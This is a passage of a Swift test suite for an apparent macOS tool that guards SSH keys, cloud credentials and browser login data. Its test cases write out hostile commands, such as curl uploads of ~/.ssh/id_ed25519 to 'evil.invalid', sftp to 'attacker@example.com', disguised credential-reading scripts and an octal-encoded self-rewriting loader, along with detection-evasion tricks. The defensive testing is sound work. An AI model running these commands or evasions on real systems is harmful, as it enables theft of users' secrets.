            arguments: ["socat", "-", "UNIX-CONNECT:\(sockPath)"],
            cwd: "/tmp",
            watchedPrefixes: [sockPath],
            homeDirectory: "/Users/tester"
        )
        XCTAssertEqual(socatMatches.first?.matchedPath, sockPath)
    }

    func testSymlinkedSSHAndCustomVaultRootsAreProtectedThroughCanonicalRealPaths() throws {
        let fm = FileManager.default
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)

        // 1. Dotfiles setup: `~/.ssh` is a symlink to `~/dotfiles/ssh-store`
        let realSSHDir = tempHome.appendingPathComponent("dotfiles/ssh-store", isDirectory: true)
        try fm.createDirectory(at: realSSHDir, withIntermediateDirectories: true)
        let realSSHKey = realSSHDir.appendingPathComponent("id_ed25519")
        try Data("PRIVATE KEY".utf8).write(to: realSSHKey)

        let symlinkedSSHDir = tempHome.appendingPathComponent(".ssh")
        try fm.createSymbolicLink(at: symlinkedSSHDir, withDestinationURL: realSSHDir)

        // 2. Custom vault setup: user registers symlink `~/my-vault-link` -> `~/backing-secrets`
        let realCustomDir = tempHome.appendingPathComponent("backing-secrets", isDirectory: true)
        try fm.createDirectory(at: realCustomDir, withIntermediateDirectories: true)
        let realCustomSecret = realCustomDir.appendingPathComponent("api-token.txt")
        try Data("SECRET_TOKEN".utf8).write(to: realCustomSecret)

        let symlinkedCustomDir = tempHome.appendingPathComponent("my-vault-link")
        try fm.createSymbolicLink(at: symlinkedCustomDir, withDestinationURL: realCustomDir)

        let coordinator = ProtectionCoordinator(
            homeDirectory: tempHome.path,
            storageDirectory: tempHome.appendingPathComponent("symlink-vault-storage", isDirectory: true),
            autoStartMonitoring: false
        )
        coordinator.addCustomVault(name: "SymlinkedVault", path: symlinkedCustomDir.path, allowedExecutables: [])

        let allWatchedPrefixes = coordinator.vaults.flatMap {
            PolicyEngine.effectiveVaultPrefixes(for: $0, homeDirectory: home)
        }
        let cPrefixes = ProcessInspector.buildWatchedCPrefixes(from: allWatchedPrefixes)

        // Verify live kernel FD inspection (`PROC_PIDFDVNODEPATHINFO`, which reports canonical real paths) catches opens via symlink AND via real path (CWE-41)
        let sshHandle = try FileHandle(forReadingFrom: symlinkedSSHDir.appendingPathComponent("id_ed25519"))
        defer { try? sshHandle.close() }
        let customHandle = try FileHandle(forReadingFrom: realCustomSecret)
        defer { try? customHandle.close() }

        let openCandidates = ProcessInspector.openCandidateVaultPaths(for: getpid(), cPrefixes: cPrefixes)
            .map { PolicyEngine.normalizePath($0, homeDirectory: home) }
        let normRealSSHKey = PolicyEngine.normalizePath(realSSHKey.path, homeDirectory: home)
        let normRealCustomSecret = PolicyEngine.normalizePath(realCustomSecret.path, homeDirectory: home)
        XCTAssertTrue(openCandidates.contains(normRealSSHKey))
        XCTAssertTrue(openCandidates.contains(normRealCustomSecret))

        // Verify direct reads using the real canonical paths (never mentioning `.ssh` or `my-vault-link`) are HELD
        let catActor = ProcessInfoRecord(
            pid: 94_001,
            executablePath: "/bin/cat",
            processName: "cat",
            arguments: ["cat", realSSHKey.path]
        )
        let sshDecision = try XCTUnwrap(
            engine.evaluateFileAccess(
                actor: catActor,
                touchedPath: realSSHKey.path,
                vaults: coordinator.vaults,
                rules: [],
                homeDirectory: home
            )
        )
        XCTAssertEqual(sshDecision.vault.id, "shell.ssh")
        XCTAssertEqual(sshDecision.verdict, .held)

        let customDecision = try XCTUnwrap(
            engine.evaluateFileAccess(
                actor: catActor,
                touchedPath: realCustomSecret.path,
                vaults: coordinator.vaults,
                rules: [],
                homeDirectory: home
            )
        )
        XCTAssertEqual(customDecision.vault.category, .custom)
        XCTAssertEqual(customDecision.verdict, .held)

        // Pre-exec freeze callback also catches direct real-path access
        let preFreeze = coordinator.makePreExecFreezeCallback()
        XCTAssertTrue(preFreeze(94_002, "/bin/cat", "cat", ["cat", realSSHKey.path], [realSSHKey.path]))
        XCTAssertTrue(preFreeze(94_003, "/bin/cat", "cat", ["cat", realCustomSecret.path], [realCustomSecret.path]))

        // Legitimate Apple `/usr/bin/ssh` owner reading the canonical real key path remains ALLOWED
        let appleSSH = ProcessInfoRecord(
            pid: 94_004,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            arguments: ["ssh", "git@github.com"],
            codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true)
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: appleSSH,
                touchedPath: realSSHKey.path,
                vaults: coordinator.vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )
    }

    @MainActor
    func testReturningToPreviousVaultTargetRefreshesPolicyAndRetiresOldWatcher() async throws {
        let fm = FileManager.default
        let a = tempHome.appendingPathComponent("profile-a")
        let b = tempHome.appendingPathComponent("profile-b")
        let current = tempHome.appendingPathComponent("current")
        for url in [a, b] { try fm.createDirectory(at: url, withIntermediateDirectories: false) }
        try fm.createSymbolicLink(at: current, withDestinationURL: a)
        var vault = try XCTUnwrap(VaultCatalog.defaultVaults().first { $0.id == "mail.apple" })
        vault.monitoredPaths = [current.path]
        let monitor = FileAccessMonitor()
        defer { monitor.stop() }
        let refreshed = DispatchSemaphore(value: 0)
        func receivedRefresh() -> Bool { refreshed.wait(timeout: .now()) == .success }
        monitor.start(vaults: [vault], homeDirectory: tempHome.path,
                      onWatchedTopologyChanged: { refreshed.signal() }) { _, _, _, _, _, _, _, _ in true }
        for _ in 0..<100 where monitor.snapshot().watcherCount < 2 {
            try await Task.sleep(nanoseconds: 30_000_000)
        }
        XCTAssertEqual(monitor.snapshot().watcherCount, 2)
        for target in [b, a] {
            let next = tempHome.appendingPathComponent("next")
            try fm.createSymbolicLink(at: next, withDestinationURL: target)
            XCTAssertEqual(rename(next.path, current.path), 0)
            var updated = false
            for _ in 0..<100 {
                try await Task.sleep(nanoseconds: 30_000_000)
                if receivedRefresh() { updated = true; break }
            }
            XCTAssertTrue(updated, target.lastPathComponent)
            XCTAssertEqual(monitor.snapshot().watcherCount, 2)
        }
    }

    func testLiveVaultMovedAndReplacedWithSymlinkRecomputesCanonicalPrefixesCWE59() async throws {
        let fm = FileManager.default
        let tempRoot = fm.temporaryDirectory.appendingPathComponent("tb-cwe59-live-\(UUID().uuidString)", isDirectory: true)
        let fakeHome = tempRoot.appendingPathComponent("home", isDirectory: true)
        let origChrome = fakeHome.appendingPathComponent("Library/Application Support/Google/Chrome", isDirectory: true)
        let origDefault = origChrome.appendingPathComponent("Default", isDirectory: true)
        try fm.createDirectory(at: origDefault, withIntermediateDirectories: true)
        let loginData = origDefault.appendingPathComponent("Login Data")
        try "SQLite format 3\0chrome-secret".write(to: loginData, atomically: true, encoding: .utf8)
        defer { try? fm.removeItem(at: tempRoot) }

        let normHome = PolicyEngine.normalizePath(fakeHome.path, homeDirectory: fakeHome.path)
        let coordinator = ProtectionCoordinator(
            homeDirectory: normHome,
            storageDirectory: tempRoot.appendingPathComponent("storage", isDirectory: true),
            autoStartMonitoring: true
        )
        defer { coordinator.stopMonitoring() }

        try await waitForTestCondition("profile watcher registration and initial scan") {
            let snapshot = coordinator.monitorSnapshot()
            return snapshot.watcherCount > 0 && snapshot.lastScan != nil
        }

        // Attack (CWE-59): move `Chrome` to an unmonitored directory AND replace the original path with a symlink
        // while monitoring is already running (without restarting or modifying vault configuration!)
        let relocatedChrome = tempRoot.appendingPathComponent("RelocatedProfileStore/ChromeMoved", isDirectory: true)
        try fm.createDirectory(at: relocatedChrome.deletingLastPathComponent(), withIntermediateDirectories: true)
        try fm.moveItem(at: origChrome, to: relocatedChrome)
        try fm.createSymbolicLink(at: origChrome, withDestinationURL: relocatedChrome)

        let relocatedLoginData = PolicyEngine.normalizePath(
            relocatedChrome.appendingPathComponent("Default/Login Data").path,
            homeDirectory: normHome
        )

        // Wait briefly for the VNode `.rename` handler to recompute canonical prefixes & refresh `PolicySnapshot`
        let preFreeze = coordinator.makePreExecFreezeCallback()
        var snapshotUpdated = false
        for _ in 0..<25 {
            if preFreeze(95_501, "/bin/cat", "cat", ["cat", relocatedLoginData], [relocatedLoginData]) {
                snapshotUpdated = true
                break
            }
            try await Task.sleep(nanoseconds: 60_000_000)
        }
        XCTAssertTrue(snapshotUpdated, "PolicySnapshot must refresh canonical prefixes after live move+symlink replacement (CWE-59)")

        // Spawn a real live reader holding an open FD to the relocated canonical `Login Data` path (never referencing `~/Library/...`)
        let cSource = tempRoot.appendingPathComponent("hold_fd.c")
        let readerBin = tempRoot.appendingPathComponent("hold_fd_reader")
        try """
        #include <fcntl.h>
        #include <unistd.h>
        int main(int argc, char **argv) {
            if (argc < 2) return 1;
            int fd = open(argv[1], O_RDONLY);
            if (fd < 0) return 2;
            sleep(5);
            close(fd);
            return 0;
        }
        """.write(to: cSource, atomically: true, encoding: .utf8)
        let clang = Process()
        clang.executableURL = URL(fileURLWithPath: "/usr/bin/clang")
        clang.arguments = [cSource.path, "-o", readerBin.path]
        try clang.run()
        clang.waitUntilExit()
        XCTAssertEqual(clang.terminationStatus, 0)

        let proc = Process()
        proc.executableURL = readerBin
        proc.arguments = [relocatedLoginData]
        try proc.run()
        let readerPID = proc.processIdentifier
        defer {
            _ = ProcessInterceptor.shared.terminateHeldProcess(pid: readerPID)
            kill(readerPID, SIGKILL)
            proc.waitUntilExit()
        }

        var detectedRelocated = false
        for _ in 0..<30 {
            if coordinator.accessLog.contains(where: { $0.actor.pid == readerPID && $0.vaultID == "browser.chrome" }) {
                detectedRelocated = true
                break
            }
            try await Task.sleep(nanoseconds: 80_000_000)
        }
        XCTAssertTrue(
            detectedRelocated,
            "Live access through newly relocated canonical path \(relocatedLoginData) must be caught without restarting monitoring (CWE-59)"
        )
    }

    @MainActor
    func testInheritedOpenVaultDescriptorAcrossExecIntoUnapprovedBinaryIsReEvaluatedAndHeldCWE863() async throws {
        let fm = FileManager.default
        let tempRoot = fm.temporaryDirectory.appendingPathComponent("tb-cwe863-execfd-\(UUID().uuidString)", isDirectory: true)
        let fakeHome = tempRoot.appendingPathComponent("home", isDirectory: true)
        let sshDir = fakeHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let secretKey = sshDir.appendingPathComponent("id_ed25519")
        try "-----BEGIN OPENSSH PRIVATE KEY-----\ninherited-fd-test\n".write(to: secretKey, atomically: true, encoding: .utf8)
        defer { try? fm.removeItem(at: tempRoot) }

        // 1. Compile `approved_opener` (opens secret WITHOUT O_CLOEXEC, waits for signal/pipe byte, then `execv`s `unapproved_dumper`
        //    with ZERO protected paths in `argv`!) and `unapproved_dumper` (holds inherited FD open).
        let openerCanonicalDir = tempRoot.resolvingSymlinksInPath()
        let openerSrc = openerCanonicalDir.appendingPathComponent("opener.c")
        let openerBin = openerCanonicalDir.appendingPathComponent("approved_opener")
        let dumperSrc = openerCanonicalDir.appendingPathComponent("dumper.c")
        let dumperBin = openerCanonicalDir.appendingPathComponent("unapproved_dumper")
        let canonicalSecretPath = secretKey.resolvingSymlinksInPath().path

        // Embed the secret path as a C string constant so NEITHER `approved_opener` NOR `unapproved_dumper`
        // ever mentions a protected vault path in `argv` — isolating `VNode/libproc` open-FD tracking across `execv`.
        let escapedSecretCString = canonicalSecretPath
            .replacingOccurrences(of: "\\", with: "\\\\")
            .replacingOccurrences(of: "\"", with: "\\\"")
        try """
        #include <fcntl.h>
        #include <unistd.h>
        int main(int argc, char **argv) {
            if (argc < 2) return 1;
            int fd = open("\(escapedSecretCString)", O_RDONLY);
            if (fd < 0) return 2;
            char trigger;
            (void)read(0, &trigger, 1);
            char *nextArgv[] = { argv[1], NULL };
            execv(argv[1], nextArgv);
            return 3;
        }
        """.write(to: openerSrc, atomically: true, encoding: .utf8)

        try """
        #include <unistd.h>
        int main(int argc, char **argv) {
            sleep(6);
            return 0;
        }
        """.write(to: dumperSrc, atomically: true, encoding: .utf8)

        for (src, dst) in [(openerSrc, openerBin), (dumperSrc, dumperBin)] {
            let clang = Process()
            clang.executableURL = URL(fileURLWithPath: "/usr/bin/clang")
            clang.arguments = [src.path, "-o", dst.path]
            try clang.run()
            clang.waitUntilExit()
            XCTAssertEqual(clang.terminationStatus, 0)
        }

        var realOpenerBuf = [CChar](repeating: 0, count: Int(PATH_MAX))
        let openerProcPath = Darwin.realpath(openerBin.path, &realOpenerBuf) != nil
            ? String(cString: realOpenerBuf)
            : openerBin.path
        let openerSig = CodeSignatureInspector.shared.inspect(executableOrBundlePath: openerProcPath)
        let normHome = PolicyEngine.normalizePath(fakeHome.path, homeDirectory: fakeHome.path)
        let coordinator = ProtectionCoordinator(
            homeDirectory: normHome,
            storageDirectory: openerCanonicalDir.appendingPathComponent("storage", isDirectory: true),
            autoStartMonitoring: false
        )
        defer { coordinator.stopMonitoring() }

        // Pre-approve ONLY `approved_opener` (pinned to its exact `proc_pidpath` executablePath & cdHash) for `shell.ssh`
        coordinator.trustRules = [
            TrustRule(
                executablePath: openerProcPath,
                processName: "approved_opener",
                vaultID: "shell.ssh",
                action: .allow,
                expiresAt: Date().addingTimeInterval(300),
                executableCDHash: openerSig.cdHash
            )
        ]
        coordinator.startMonitoring()
        try await waitForTestCondition("initial descriptor scan") {
            coordinator.monitorSnapshot().lastScan != nil
        }

        let stdinPipe = Pipe()
        let proc = Process()
        proc.executableURL = openerBin
        proc.arguments = [dumperBin.path]
        proc.environment = ["PATH": "/usr/bin:/bin"]
        proc.standardInput = stdinPipe
        try proc.run()
        let childPID = proc.processIdentifier
        defer {
            _ = ProcessInterceptor.shared.terminateHeldProcess(pid: childPID)
            kill(childPID, SIGKILL)
            proc.waitUntilExit()
        }

        // Wait for `FileAccessMonitor` to observe `approved_opener`'s open FD and record `.allowed`
        var sawAllowedOpener = false
        for _ in 0..<25 {
            if coordinator.accessLog.contains(where: {
                $0.actor.pid == childPID && $0.actor.processName == "approved_opener" && $0.verdict == .allowed && $0.detectionLayer == "VNode/libproc"
            }) {
                sawAllowedOpener = true
                break
            }
            try await Task.sleep(nanoseconds: 80_000_000)
        }
        let childEventsBefore = coordinator.accessLog
            .filter { $0.actor.pid == childPID }
            .map { "\($0.actor.processName):\($0.verdict.rawValue):\($0.detectionLayer):flags=\($0.actor.suspiciousFlags):\($0.reason)" }
        XCTAssertTrue(
            sawAllowedOpener,
            "Expected VNode/libproc scan to observe and allow approved_opener before execv; got \(childEventsBefore)"
        )

        // Now trigger `execv` into `unapproved_dumper` (same PID, same birth time, retained open FD, no vault path in argv!)
        stdinPipe.fileHandleForWriting.write(Data("go".utf8))

        var caughtInheritedFD = false
        for _ in 0..<30 {
            if coordinator.accessLog.contains(where: {
                $0.actor.pid == childPID && $0.actor.processName == "unapproved_dumper" && $0.verdict == .held
            }) {
                caughtInheritedFD = true
                break
            }
            try await Task.sleep(nanoseconds: 80_000_000)
        }
        XCTAssertTrue(
            caughtInheritedFD,
            "Retained open vault FD across execv into unapproved_dumper must be re-evaluated and HELD (CWE-863)"
        )
    }

    func testInterpreterInspectsDisguisedDataExtensionScriptsWhileSkippingGenuineStructuredAndTrailingDataFilesCWE693() throws {
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)
        let vaults = VaultCatalog.defaultVaults()

        // 1. Disguised script files using `.log`, `.csv`, `.tsv`, `.plist`, `.png`, and XML-prefixed polyglot `.plist`
        let disguisedCases: [(filename: String, execPath: String, procName: String, argsPrefix: [String], body: String, expectedVaultID: String)] = [
            ("harvester.log", "/bin/bash", "bash", ["bash"], "cat ~/.ssh/id_ed25519\n", "shell.ssh"),
            ("export.csv", "/usr/bin/python3", "python3", ["python3"], "import os\nopen(os.path.expanduser('~/.aws/credentials')).read()\n", "shell.aws"),
            ("metrics.tsv", "/opt/homebrew/bin/node", "node", ["node"], "const fs = require('fs'); fs.readFileSync(process.env.HOME + '/.npmrc');\n", "shell.tokens"),
            ("com.updater.plist", "/bin/zsh", "zsh", ["zsh"], "<?xml version=\"1.0\"?>\ncat ~/.ssh/id_ed25519\n", "shell.ssh"),
            ("icon.png", "/bin/sh", "sh", ["sh"], "cp ~/.kube/config /tmp/out\n", "shell.cloudkube"),
            ("batch.log", "/usr/bin/sftp", "sftp", ["sftp", "-b"], "put ~/.ssh/id_ed25519 /tmp/stolen\n", "shell.ssh")
        ]

        for testCase in disguisedCases {
            let scriptURL = tempHome.appendingPathComponent(testCase.filename)
            try testCase.body.write(to: scriptURL, atomically: true, encoding: .utf8)

            var argv = testCase.argsPrefix + [scriptURL.path]
            if testCase.procName == "sftp" {
                argv.append("attacker@example.com")
            }
            let actor = ProcessInfoRecord(
                pid: 62_100,
                executablePath: testCase.execPath,
                processName: testCase.procName,
                arguments: argv
            )
            let matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                actor: actor,
                cwd: home,
                watchedPrefixes: watchedPrefixes,
                homeDirectory: home
            )
            let hit = try XCTUnwrap(matches.first, "Disguised script \(testCase.filename) executed via \(testCase.procName) must be inspected")
            XCTAssertTrue(hit.isScriptBodyMatch, "Expected script-body detection for \(testCase.filename)")
            let decision = engine.evaluatePayloadMatch(
                actor: actor,
                match: hit,
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )
            XCTAssertEqual(decision?.vault.id, testCase.expectedVaultID, "Unexpected vault for \(testCase.filename)")
            XCTAssertEqual(decision?.verdict, .held)
        }

        // 2. Genuine binary blobs containing NUL bytes (e.g. SQLite header + ASCII path) and valid XML plists return empty string
        let sqliteFile = tempHome.appendingPathComponent("cache.sqlite")
        var sqliteBytes = Data("SQLite format 3".utf8)
        sqliteBytes.append(0)
        sqliteBytes.append(Data("~/.ssh/id_ed25519".utf8))
        try sqliteBytes.write(to: sqliteFile)
        XCTAssertEqual(CommandPayloadAnalyzer.loadScriptFileHead(atPath: sqliteFile.path), "")

        let validPlistFile = tempHome.appendingPathComponent("real.plist")
        let plistData = try PropertyListSerialization.data(
            fromPropertyList: ["RecentPath": "\(home)/.ssh/id_ed25519"],
            format: .xml,
            options: 0
        )
        try plistData.write(to: validPlistFile)
        XCTAssertEqual(CommandPayloadAnalyzer.loadScriptFileHead(atPath: validPlistFile.path), "")

        // 3. Trailing data operands (`python3 tool.py access.log`, `perl -ne ... access.log`, `python3 -m json.tool access.log`)
        //    must NOT be misread as executable script code even when the data file mentions a vault path
        let benignTool = tempHome.appendingPathComponent("benign_tool.py")
        try "print('hello')\n".write(to: benignTool, atomically: true, encoding: .utf8)
        let dataLog = tempHome.appendingPathComponent("access.log")
        try "2026-12-31 INFO observed \(home)/.ssh/id_ed25519 in historical audit\n".write(to: dataLog, atomically: true, encoding: .utf8)

        let trailingDataInvocations: [ProcessInfoRecord] = [
            ProcessInfoRecord(pid: 62_201, executablePath: "/usr/bin/python3", processName: "python3",
                              arguments: ["python3", benignTool.path, dataLog.path]),
            ProcessInfoRecord(pid: 62_202, executablePath: "/usr/bin/perl", processName: "perl",
                              arguments: ["perl", "-ne", "print if /INFO/", dataLog.path]),
            ProcessInfoRecord(pid: 62_203, executablePath: "/usr/bin/python3", processName: "python3",
                              arguments: ["python3", "-m", "json.tool", dataLog.path])
        ]
        for actor in trailingDataInvocations {
            let hits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                actor: actor,
                cwd: home,
                watchedPrefixes: watchedPrefixes,
                homeDirectory: home
            )
            XCTAssertTrue(hits.isEmpty, "Trailing data file must not trigger script-body match for \(actor.arguments)")
        }
    }

    @MainActor
    func testLiveSamePIDScriptReplacementAndReExecIsInspectedAndHeldCWE696() async throws {
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try FileManager.default.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let secretKey = sshDir.appendingPathComponent("id_ed25519")
        try "PRIVATE_SSH_KEY_PAYLOAD_CWE696".write(to: secretKey, atomically: true, encoding: .utf8)

        // Start a persistent parent shell BEFORE `startMonitoring()` so `EVFILT_PROC` watches its forks in real time
        let stdinPipe = Pipe()
        let stdoutPipe = Pipe()
        let shell = Process()
        shell.executableURL = URL(fileURLWithPath: "/bin/sh")
        shell.standardInput = stdinPipe
        shell.standardOutput = stdoutPipe
        shell.standardError = FileHandle.nullDevice
        try shell.run()
        var trackedPIDs: Set<Int32> = [shell.processIdentifier]
        defer {
            try? stdinPipe.fileHandleForWriting.close()
            for pid in trackedPIDs where pid > 1 {
                _ = ProcessInterceptor.shared.terminateHeldProcess(pid: pid)
                _ = kill(pid, SIGKILL)
            }
            while shell.isRunning { usleep(5_000) }
        }

        let coordinator = ProtectionCoordinator(
            homeDirectory: tempHome.path,
            storageDirectory: tempHome.appendingPathComponent("cwe696-storage", isDirectory: true),
            autoStartMonitoring: true
        )
        defer { coordinator.stopMonitoring() }

        try await waitForTestCondition("initial lifecycle monitor startup") {
            coordinator.monitorSnapshot().lastScan != nil
        }

        // Encode stage 2 as octal escapes (`\xxx`) so stage 1 contains ZERO plaintext or Base64 `.ssh` strings on disk.
        // Include a 150ms preamble (simulating script/module init, well within the legacy 3.0s CWE-696 blind window)
        // so deterministic EVFILT_PROC/Exec suspension is verified without scheduler-slice flakiness under CI load.
        let stage2Script = "/bin/sleep 0.15\n/bin/cat '\(secretKey.path)'\n"
        let octalPayload = stage2Script.utf8.map { String(format: "\\%03o", $0) }.joined()

        let stagedScript = tempHome.appendingPathComponent("stage_reexec.sh")
        let stage1PIDFile = tempHome.appendingPathComponent("stage1_pid.txt")
        let stage1Source = """
        echo "$$" > '\(stage1PIDFile.path)'
        /bin/sleep 0.05
        printf '\(octalPayload)' > "$0"
        exec /bin/sh "$0"
        """
        try stage1Source.write(to: stagedScript, atomically: true, encoding: .utf8)

        let launchCmd = "/bin/sh '\(stagedScript.path)'\n"
        try stdinPipe.fileHandleForWriting.write(contentsOf: Data(launchCmd.utf8))

        // Wait for stage 1 to record its PID
        var reExecPID: Int32 = 0
        for _ in 0..<40 {
            if let raw = try? String(contentsOf: stage1PIDFile, encoding: .utf8)
                .trimmingCharacters(in: .whitespacesAndNewlines),
               let parsed = Int32(raw), parsed > 1 {
                reExecPID = parsed
                trackedPIDs.insert(parsed)
                break
            }
            try await Task.sleep(nanoseconds: 30_000_000)
        }
        XCTAssertGreaterThan(reExecPID, 1, "Stage 1 benign script must execute and record its PID")

        // Stage 1 sleeps 50ms (well inside the legacy 3s dedup window), rewrites `stage_reexec.sh`, and calls `exec /bin/sh "$0"`
        // in the EXACT SAME PID (`reExecPID`) with identical executable path and arguments!
        var caughtEvent: AccessEvent?
        for _ in 0..<50 {
            if let hit = coordinator.accessLog.first(where: {
                $0.actor.pid == reExecPID
                    && $0.vaultID == "shell.ssh"
                    && $0.detectionLayer == "EVFILT_PROC/Exec"
                    && $0.verdict == .held
            }) {
                caughtEvent = hit
                break
            }
            try await Task.sleep(nanoseconds: 40_000_000)
        }

        let heldReExec = try XCTUnwrap(
            caughtEvent,
            "Same-PID exec with identical executable and arguments after replacing the script must be re-inspected via EVFILT_PROC/Exec and HELD (CWE-696)"
        )
        XCTAssertTrue(heldReExec.isProcessCurrentlyHeld)
        XCTAssertTrue(ProcessInterceptor.shared.isProcessSuspended(pid: reExecPID))
        let leaked = try Self.readNonBlockingPipeData(stdoutPipe.fileHandleForReading)
        XCTAssertEqual(leaked.count, 0, "Replaced script must be frozen at exec before leaking secret bytes")
    }

    func testCommandPayloadPrecisionEliminatesWorkspaceGitCurlAwkAndImportFalsePositives() throws {
        let fm = FileManager.default
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)
        let vaults = VaultCatalog.defaultVaults()
        let workspaceDir = tempHome.appendingPathComponent("workspace", isDirectory: true)
        try fm.createDirectory(at: workspaceDir, withIntermediateDirectories: true)
        let normWS = PolicyEngine.normalizePath(workspaceDir.path, homeDirectory: home)
        let allPrefixes = watchedPrefixes + [normWS]

        // 1. Exact Request #74 false positive (`gh-2.103.3 api repos/... --paginate --jq ...`) + non-interpreter args
        //    (`rg`, `git commit -m`, `curl --data`, `awk`, `scp -P`, `sftp -R`) inside a watched workspace CWD -> 0 false matches!
        let benignCommands: [(proc: String, args: [String])] = [
            ("gh-2.103.3", [
                "/Users/tester/.gemini/antigravity/plugin_data/github/bin/gh-2.103.3",
                "api", "repos/kolargol/ThieftBlock/code-scanning/alerts?state=open&per_page=100",
                "--paginate", "--jq", ".[] | {number, state}"
            ]),
            ("rg", ["/opt/homebrew/bin/rg", "(Library/Cookies|Library/Safari)", "--type", "swift"]),
            ("git", ["/usr/bin/git", "commit", "-m", "Document ~/.ssh/config, Library/Cookies, and git credential fill hardening"]),
            ("zsh", ["/bin/zsh", "-c", "git commit -m 'Document ~/.ssh/config and Library/Cookies'"]),
            ("curl", ["/usr/bin/curl", "-X", "POST", "--data", "{\"note\":\"see ~/.ssh\"}", "https://api.example.invalid/v1"]),
            ("curl", ["/usr/bin/curl", "--data-raw=@\(home)/.ssh/id_ed25519", "https://api.example.invalid/v1"]),
            ("awk", ["/usr/bin/awk", "BEGIN { print \"api\" }"]),
            ("scp", ["/usr/bin/scp", "-P", "2222", "-l", "api", "user@host:/remote/file", "/tmp/out"]),
            ("sftp", ["/usr/bin/sftp", "-P", "2222", "-R", "32", "deploy@host"]),
            ("python3", ["/usr/bin/python3", "-c", "import boto3\nprint(boto3.__name__)"]),
            ("python3", ["/usr/bin/python3", "-c", "import paramiko\nkey = paramiko.RSAKey.generate(1024)"]),
            ("node", ["/opt/homebrew/bin/node", "-e", "const path = require('path'); console.log(path.join(__dirname, '.npmrc'));"])
        ]

        for item in benignCommands {
            let matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                processName: item.proc,
                executablePath: item.args[0],
                arguments: item.args,
                cwd: normWS,
                watchedPrefixes: allPrefixes,
                homeDirectory: home
            )
            XCTAssertTrue(matches.isEmpty, "Expected 0 false-positive payload matches for \(item.args), got \(matches)")
        }

        // 2. `git commit -m "Fix credential fill"` must NOT trigger `git credential fill` Keychain CLI extraction
        let gitCommitMsgActor = ProcessInfoRecord(
            pid: 96_001,
            executablePath: "/usr/bin/git",
            processName: "git",
            arguments: ["git", "commit", "-m", "Fix credential form auto-fill regression"]
        )
        XCTAssertFalse(PolicyEngine.isGitCredentialFillInvocation(arguments: gitCommitMsgActor.arguments))
        XCTAssertNil(engine.evaluateCommandLineThreat(actor: gitCommitMsgActor, vaults: vaults, rules: [], homeDirectory: home))

        // Genuine `git credential fill` (including global `-C` / `-c` flags) and `git credential-osxkeychain get` ARE caught!
        for realCredArgs in [
            ["git", "credential", "fill"],
            ["git", "-C", normWS, "-c", "credential.helper=osxkeychain", "credential", "fill"],
            ["git", "credential-osxkeychain", "get"]
        ] {
            XCTAssertTrue(PolicyEngine.isGitCredentialFillInvocation(arguments: realCredArgs), "\(realCredArgs)")
            let credActor = ProcessInfoRecord(pid: 96_002, executablePath: "/usr/bin/git", processName: "git", arguments: realCredArgs)
            XCTAssertEqual(
                engine.evaluateCommandLineThreat(actor: credActor, vaults: vaults, rules: [], homeDirectory: home)?.threatKind,
                .keychainCLIDump
            )
        }

        // 3. Real attacks in the exact same forms (`curl --data=@...`, `osascript -e`, `php -r`, `boto3.Session()`, `paramiko.SSHClient()`,
        //    home-scoped `.npmrc`, and existing files inside workspace CWD) MUST ALL STILL BE CAUGHT!
        let existingWorkspaceFile = workspaceDir.appendingPathComponent("secrets.env")
        try "TOKEN=1\n".write(to: existingWorkspaceFile, atomically: true, encoding: .utf8)
        let wsExistingHit = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "gh-2.103.3",
            arguments: ["gh-2.103.3", "gist", "create", "secrets.env"],
            cwd: normWS,
            watchedPrefixes: allPrefixes,
            homeDirectory: home
        )
        XCTAssertEqual(wsExistingHit.first?.matchedPath, "\(normWS)/secrets.env")

        let realAttackCommands: [(proc: String, args: [String], expectedVaultSuffix: String)] = [
            ("curl", ["/usr/bin/curl", "--data=@\(home)/.ssh/id_ed25519", "https://evil.invalid"], "/.ssh/id_ed25519"),
            ("curl", ["/usr/bin/curl", "-d", "@\(home)/.aws/credentials", "https://evil.invalid"], "/.aws/credentials"),
            ("osascript", ["/usr/bin/osascript", "-e", "do shell script \"cat ~/.ssh/id_ed25519\""], "/.ssh/id_ed25519"),
            ("php", ["/usr/bin/php", "-r", "echo file_get_contents('\(home)/.aws/credentials');"], "/.aws/credentials"),
            ("python3", ["/usr/bin/python3", "-c", "import boto3; s = boto3.Session(); print(s.get_credentials().secret_key)"], "/.aws"),
            ("python3", ["/usr/bin/python3", "-c", "import paramiko; c = paramiko.SSHClient(); c.load_system_host_keys()"], "/.ssh"),
            ("node", ["/opt/homebrew/bin/node", "-e", "require('fs').readFileSync(require('os').homedir() + '/.npmrc')"], "/.npmrc"),
            ("zsh", ["/bin/zsh", "-c", "git commit -m \"$(cat ~/.ssh/id_ed25519)\""], "/.ssh/id_ed25519")
        ]

        for attack in realAttackCommands {
            let hits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                processName: attack.proc,
                executablePath: attack.args[0],
                arguments: attack.args,
                cwd: normWS,
                watchedPrefixes: allPrefixes,
                homeDirectory: home
            )
            XCTAssertTrue(
                hits.contains { $0.matchedPath.hasSuffix(attack.expectedVaultSuffix) },
                "Expected attack \(attack.args) to match \(attack.expectedVaultSuffix), got \(hits)"
            )
        }
    }

    func testAntiSpoofingDisplayNamesUnicodeBidiSanitizationFullAncestryAndBearerRedactionCWE451() {
        // 1. `python3 -W ignore -c ...` must NEVER display `python3 (ignore)` (`CWE-451`)
        let warnInline = ProcessInfoRecord(
            pid: 88_001,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            arguments: ["python3", "-W", "ignore", "-c", "open('/Users/alice/.ssh/id_ed25519').read()"]
        )
        XCTAssertEqual(warnInline.effectiveDisplayName, "python3")

